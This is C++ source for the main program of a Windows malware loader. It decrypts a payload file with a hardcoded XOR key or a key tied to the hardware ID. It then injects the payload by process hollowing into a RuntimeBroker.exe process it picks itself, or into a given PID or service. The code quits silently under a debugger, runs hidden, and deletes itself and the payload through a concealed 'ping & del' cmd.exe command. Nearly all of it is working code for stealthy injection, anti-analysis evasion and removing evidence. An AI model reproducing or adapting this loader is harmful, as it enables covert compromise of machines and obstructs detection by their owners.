#include "hollow_inplace.h"
#include "service_pid.h"
#include "hwid_crypt.h"
#include "antidebug.h"
#include <cstdio>
#include <cstring>
#include <string>
#include <shellapi.h>
#include <psapi.h>

#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "shell32.lib")

// ---------- logging --------------------------------------------------------
static bool g_verbose = false;
#define LOGV(...) do { if (g_verbose) std::printf(__VA_ARGS__); } while (0)
#define LOG(...)  do { std::printf(__VA_ARGS__); } while (0)

// ---------- dev-mode hardcoded key -----------------------------------------
static std::vector<uint8_t> load_and_decrypt_dev(const std::wstring& path) {
    std::vector<uint8_t> out;
    HANDLE f = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ,
                           nullptr, OPEN_EXISTING, 0, nullptr);
    if (f == INVALID_HANDLE_VALUE) return out;
    LARGE_INTEGER sz{};
    GetFileSizeEx(f, &sz);
    out.resize((size_t)sz.QuadPart);
    DWORD got = 0;
    ReadFile(f, out.data(), (DWORD)out.size(), &got, nullptr);
    CloseHandle(f);
    out.resize(got);

    static const uint8_t key[16] = {
        0x4B,0x61,0x6E,0x68,0x61,0x4B,0x61,0x6E,0x68,
        0x61,0x4B,0x61,0x6E,0x68,0x61,0x21
    };
    for (size_t i = 0; i < out.size(); ++i)
        out[i] ^= key[i % sizeof(key)];
    return out;
}

// ---------- auto target picker ---------------------------------------------
// Smallest-working-set RuntimeBroker. That's the idle one Windows isn't
// actively routing UWP calls through.
static DWORD pick_runtimebroker() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32W pe{ sizeof(pe) };
    DWORD  best_pid = 0;
    SIZE_T best_ws  = (SIZE_T)-1;

    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"RuntimeBroker.exe") != 0) continue;

            HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION,
                                   FALSE, pe.th32ProcessID);
            if (!h) continue;

            PROCESS_MEMORY_COUNTERS pmc{};
            if (GetProcessMemoryInfo(h, &pmc, sizeof(pmc))) {
                if (pmc.WorkingSetSize < best_ws) {
                    best_ws  = pmc.WorkingSetSize;
                    best_pid = pe.th32ProcessID;
                }
            }
            CloseHandle(h);
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return best_pid;
}

// ---------- self destruct --------------------------------------------------
static void self_destruct(const std::wstring& payload_path) {
    if (!payload_path.empty())
        DeleteFileW(payload_path.c_str());

    wchar_t self[MAX_PATH] = {};
    DWORD n = GetModuleFileNameW(nullptr, self, MAX_PATH);
    if (!n || n >= MAX_PATH) return;

    wchar_t cmd[1024] = {};
    _snwprintf(cmd, 1024,
               L"/c ping 127.0.0.1 -n 3 > nul & "
               L"del /f /q \"%ls\" > nul 2>&1",
               self);

    STARTUPINFOW si{ sizeof(si) };
    si.dwFlags     = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi{};

    if (CreateProcessW(L"C:\\Windows\\System32\\cmd.exe", cmd,
                       nullptr, nullptr, FALSE, CREATE_NO_WINDOW,
                       nullptr, nullptr, &si, &pi)) {
        if (pi.hProcess) CloseHandle(pi.hProcess);
        if (pi.hThread)  CloseHandle(pi.hThread);
    }
}

// ---------- usage ----------------------------------------------------------
static void usage() {
    std::puts("usage:");
    std::puts("  loader --auto [flags] payload.bin");
    std::puts("  loader --pid <PID> [flags] payload.bin");
    std::puts("  loader --service <name> [flags] payload.bin");
    std::puts("flags:");
    std::puts("  --dev        use hardcoded XOR key instead of HWID");
    std::puts("  --keep       skip self-delete of loader + payload");
    std::puts("  --verbose    print progress to console");
}

// ---------- main -----------------------------------------------------------
int wmain(int argc, wchar_t** argv) {
    DWORD        pid         = 0;
    std::wstring service;
    std::wstring pay_path;
    bool         dev_mode    = false;
    bool         keep        = false;
    bool         auto_target = false;

    for (int i = 1; i < argc; ++i) {
        if (wcscmp(argv[i], L"--pid") == 0 && i + 1 < argc)
            pid = wcstoul(argv[++i], nullptr, 10);
        else if (wcscmp(argv[i], L"--service") == 0 && i + 1 < argc)
            service = argv[++i];
        else if (wcscmp(argv[i], L"--auto") == 0)
            auto_target = true;
        else if (wcscmp(argv[i], L"--dev") == 0)
            dev_mode = true;
        else if (wcscmp(argv[i], L"--keep") == 0)
            keep = true;
        else if (wcscmp(argv[i], L"--verbose") == 0)
            g_verbose = true;
        else if (argv[i][0] != L'-')
            pay_path = argv[i];
    }

    if (pay_path.empty()) { usage(); return 1; }

    // ---------- antidebug gate --------------------------------------------
    if (kanha::is_being_debugged()) {
        LOGV("[!] debugger detected\n");
        return 0;
    }

    // ---------- target resolution -----------------------------------------
    if (auto_target && pid == 0 && service.empty()) {
        pid = pick_runtimebroker();
        if (!pid) {
            LOGV("[-] no RuntimeBroker, spawning one\n");
            ShellExecuteW(nullptr, L"open", L"ms-settings:",
                          nullptr, nullptr, SW_HIDE);
            Sleep(2000);
            pid = pick_runtimebroker();
        }
        if (!pid) { LOGV("[-] no target found\n"); return 1; }
        LOGV("[+] auto-target pid=%lu\n", pid);
    }

    if (!service.empty() && pid == 0) {
        pid = service_to_pid(service.c_str());
        if (!pid) { LOGV("[-] service not running\n"); return 1; }
        LOGV("[+] service -> pid %lu\n", pid);
    }

    if (!pid) { usage(); return 1; }

    // ---------- payload load + decrypt ------------------------------------
    std::vector<uint8_t> payload;
    if (dev_mode) {
        payload = load_and_decrypt_dev(pay_path);
        LOGV("[*] dev mode\n");
    } else {
        payload = kanha::load_and_decrypt_hwid(pay_path);
        LOGV("[*] hwid mode\n");
    }
    if (payload.empty()) { LOGV("[-] empty payload\n"); return 2; }
    LOGV("[*] payload %zu bytes\n", payload.size());

    // ---------- hollow ----------------------------------------------------
    InplaceHollow ih{};
    if (!hollow_inplace(pid, payload, ih)) {
        LOGV("[-] hollow failed\n");
        free_hollow(ih);
        return 3;
    }
    LOGV("[+] hollowed pid=%lu base=%p entry=%p\n",
         ih.pid, (void*)ih.new_base, (void*)ih.payload_entry);

    // ---------- cleanup ---------------------------------------------------
    if (!keep) {
        Sleep(1500);
        self_destruct(pay_path);
    }

    if (g_verbose) {
        std::puts("[+] press ENTER to restore");
        std::getchar();
        restore_inplace(ih);
        free_hollow(ih);
    } else {
        free_hollow(ih);
    }
    return 0;
}
